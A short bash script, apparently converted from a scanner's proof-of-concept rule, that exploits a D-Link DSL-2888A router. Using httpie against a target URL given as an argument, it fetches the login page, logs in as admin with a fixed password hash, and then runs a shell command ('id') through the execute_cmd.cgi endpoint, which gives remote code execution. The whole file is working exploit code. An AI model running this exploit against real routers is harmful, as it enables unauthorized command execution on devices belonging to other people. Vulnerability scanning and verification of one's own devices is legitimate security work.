#!/bin/bash
# Converted from pocs\dlink-dsl-2888a-rce.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/page/login/login.html"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/" "Content-Type:application/x-www-form-urlencoded" "username=admin&password=6b86b273ff34fce19d6b804eff5a3f5747ada4eaa22f1d49c01e52ddb7875b4b"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe GET "$1/cgi-bin/execute_cmd.cgi?timestamp=1589333279490&cmd=id"
